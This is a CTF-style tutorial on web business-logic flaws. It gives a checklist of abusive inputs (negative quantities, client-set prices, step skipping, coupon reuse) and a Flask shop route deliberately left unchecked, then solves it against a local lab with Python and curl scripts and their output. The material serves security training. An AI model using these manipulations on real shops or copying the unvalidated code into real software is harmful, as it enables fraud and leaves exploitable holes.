# Business Logic Vulnerabilities

> **Category:** Web · Advanced · **Difficulty:** Beginner → Advanced · **Lab demo:** `solves/s39_logic.py` (verified ✔)
> **Related:** [30 Race conditions](../../challenge-types/race-conditions/README.md) · [38 API authorization](../../challenge-types/api-authorization-flaws/README.md)
> **Practice first:** exercise W39 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** The code does what it was written to do, but the **rules** it enforces are incomplete or inconsistent: negative quantities, skipped workflow steps, mismatched currencies, coupon stacking, rounding, trusting client-calculated totals. There's no "injection"; you just use the features in ways the designer didn't consider.
- **Objective:** Buy the expensive flag item, reach privileged states, or bypass limits.
- **Concepts:** Invariants (balance ≥ 0, quantity > 0, step order), boundary values, state machines, numeric edge cases.
- **Why organisers use it:** Scanners can't find it; it rewards thinking like a tester.
- **Difficulty:** Varies with how hidden the broken invariant is.

## Recognition
- **Features:** shops, carts, wallets, transfers, coupons, referral programmes, subscriptions, multi-step checkouts, voting and limits.
- **Descriptions:** "You have 100 credits. The flag costs 1000.", "Coupons can't be combined", "Checkout is a 3-step process".
- **Signal:** Any number or state you control that feeds into money, counts or permissions.

## Prerequisites
**Boundary checklist.** Try each one on every numeric or state input:

| Idea | Examples |
|---|---|
| Negative numbers | `qty=-200`, `amount=-1000` (refunds, reversed transfers) |
| Zero | `qty=0`, `price=0` |
| Huge / overflow | `qty=99999999999` (integer overflow in typed backends, 32-bit wrap) |
| Fractions / rounding | `qty=0.5`, `amount=0.001` repeated (rounding in your favour) |
| Type changes | `"qty":"1"` vs `1`, arrays, `null`, scientific notation `1e9` |
| Client-supplied totals | `price`, `total`, `discount` fields in the request |
| Step skipping | jump to `/checkout/confirm` without `/payment` |
| Replays | reuse a one-time token/coupon/order id |
| Currency/unit mismatch | pay in one currency, credit in another |
| Parallel requests | → [30](../../challenge-types/race-conditions/README.md) |

## Tools
| Tool | Use | Note |
|---|---|---|
| Burp Repeater | Edit numbers and replay steps | your main tool |
| `response_analyzer.py` | Sweep boundary values at one parameter | `-p 1 -p 0 -p -1 -p -200 -p 1e9 -p 0.5` |
| A notes table | Record state before and after each action | logic bugs need careful bookkeeping |

### Scripts and automation
- **Boundary sweep** (watch the state field after each):
  ```bash
  python3 response_analyzer.py "http://t/shop/buy" -X POST -d "item=sticker&qty=FUZZ" \
    -p 1 -p 0 -p -1 -p -200 -p 0.5 -p 1e3 -p 99999999999 --show-body 120
  ```
  Reset the state between runs where the lab or challenge allows it (`/shop/reset` in this lab).

## Solving workflow
1. **Map the workflow and state:** each step, each parameter, and the state it changes (balance, stock, role). Write the intended invariants.
2. **Find inputs that influence state** (quantities, amounts, IDs, step markers, client totals).
3. **Apply the boundary checklist** to each, one at a time, checking the state after every request.
4. **Look for asymmetry:** two operations that don't mirror each other (buy subtracts `price*qty`, but refund adds `price*qty` with a different rounding).
5. **Chain small gains** if needed (repeat a +1 credit trick 1,000 times with a script).
6. **Spend the gained state** on the goal.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"You have 100 credits. Stickers cost 5. The flag costs 1000. Good luck saving up!"* Target: `POST http://localhost:5000/shop/buy`.

**Vulnerable code:**
<!-- BEGIN lab-source routes/advanced.py:shop_buy -->
_Vulnerable code: `challenges/web/scripts/lab/routes/advanced.py`_

```python
@bp.post("/shop/buy")
def shop_buy():
    item = request.form.get("item", "")
    qty = int(request.form.get("qty", "1"))                  # negative accepted
    if item not in PRICES:
        return {"error": "no such item"}, 400
    cost = PRICES[item] * qty
    if cost > SHOP["balance"]:
        return {"error": "insufficient funds", "balance": SHOP["balance"]}, 402
    SHOP["balance"] -= cost
    out = {"bought": item, "qty": qty, "balance": SHOP["balance"]}
    if item == "flag" and qty > 0:
        out["flag"] = FLAGS["39"]
    return out
```
<!-- END lab-source routes/advanced.py:shop_buy -->

**Solve script:**
<!-- BEGIN demo-code s39 -->
_File: `challenges/web/scripts/lab/solves/s39_logic.py`_

```python
"""39 Business logic: the shop validates 'can you afford it' but never 'is quantity positive'."""
import requests
from common import BASE, step, show, find_flag, done

requests.post(f"{BASE}/shop/reset")
step("Normal purchase and the expensive item")
show("1 sticker", requests.post(f"{BASE}/shop/buy", data={"item": "sticker", "qty": "1"}).json())
show("1 flag", requests.post(f"{BASE}/shop/buy", data={"item": "flag", "qty": "1"}).json())
step("Boundary values for qty: zero and negative")
show("qty=0", requests.post(f"{BASE}/shop/buy", data={"item": "sticker", "qty": "0"}).json())
show("qty=-200", requests.post(f"{BASE}/shop/buy", data={"item": "sticker", "qty": "-200"}).json())
step("Negative quantity refunded us 1000 credits. Buy the flag")
r = requests.post(f"{BASE}/shop/buy", data={"item": "flag", "qty": "1"})
show("1 flag", r.json())
done(find_flag(r.text))
```
<!-- END demo-code s39 -->

**Actual output:**
<!-- BEGIN demo-output s39 -->
```text
$ python3 solves/s39_logic.py
[*] Normal purchase and the expensive item
    1 sticker: {'balance': 95, 'bought': 'sticker', 'qty': 1}
    1 flag: {'balance': 95, 'error': 'insufficient funds'}
[*] Boundary values for qty: zero and negative
    qty=0: {'balance': 95, 'bought': 'sticker', 'qty': 0}
    qty=-200: {'balance': 1095, 'bought': 'sticker', 'qty': -200}
[*] Negative quantity refunded us 1000 credits. Buy the flag
    1 flag: {'balance': 95, 'bought': 'flag', 'flag': 'FLAG{negative_quantity_positive_balance}', 'qty': 1}
[+] FLAG: FLAG{negative_quantity_positive_balance}
```
<!-- END demo-output s39 -->

**Interpretation:** The normal purchase works (100 → 95), and the flag is refused for insufficient funds. `qty=0` is accepted (a first sign that quantity isn't range-checked). `qty=-200` makes the cost −1000; the check `cost > balance` passes (−1000 < 95), and `balance -= cost` *adds* 1000. With 1095 credits the flag purchase succeeds.

**Why it works:** The developer validated affordability but not the domain of `qty`. Every numeric input needs explicit range validation (`1 <= qty <= 100`) on the server.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s39 -->
_File: `challenges/web/scripts/lab/solves/s39_logic.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 39 Business logic from a Kali terminal: a negative quantity "refunds" credits.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000
curl -s -X POST $T/shop/reset >/dev/null
for q in 1 0 -200; do echo "sticker x$q -> $(curl -s -X POST -d item=sticker -d qty=$q $T/shop/buy)"; done
curl -s -X POST -d item=flag -d qty=1 $T/shop/buy | tee /tmp/wk/w39; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w39 | head -1)"
```
<!-- END demo-kali s39 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s39 -->
```text
$ bash solves/s39_logic.sh
sticker x1 -> {"balance":95,"bought":"sticker","qty":1}
sticker x0 -> {"balance":95,"bought":"sticker","qty":0}
sticker x-200 -> {"balance":1095,"bought":"sticker","qty":-200}
{"balance":95,"bought":"flag","flag":"FLAG{negative_quantity_positive_balance}","qty":1}

[+] FLAG: FLAG{negative_quantity_positive_balance}
```
<!-- END demo-kali-output s39 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Not tracking state:** you miss that a "failed" request still changed the balance. Re-read state after every action.
- **Testing only the obvious field:** prices, discounts and currency fields may also be accepted from the client.
- **Giving up after a 400:** `-1` rejected doesn't mean `-200` or `"-1"` (string) will be.
- **Dead end:** all values are range-checked, totals are computed server-side, and steps are enforced. Try races ([30](../../challenge-types/race-conditions/README.md)).

### Advanced techniques and variations
- **Integer overflow** in typed languages (Java `int`, Go `int32`): `qty` such that `price*qty` wraps to a small or negative number.
- **Float rounding abuse:** transfer 0.005 repeatedly where each rounds up in your favour.
- **Coupon stacking/order of operations:** apply percentage then fixed discounts in an order that yields a negative total.
- **State machine confusion:** cancel after shipping and get both the refund and the item; use the "back" step to change price after validation.

## Quick reference
| | |
|---|---|
| **Recognise** | shop/wallet/limit features; "save up", "can't combine" |
| **First 3 actions** | map invariants · negative/zero/huge/fractional values · look for client-supplied totals |
| **Tools** | Burp Repeater, response_analyzer.py, notes |
| **Key payloads** | `qty=-200` · `price=0` · `qty=1e9` · step skipping · coupon reuse |
| **Next steps** | spend gained state; combine with races |
| **Pitfalls** | not tracking state, single-field testing |
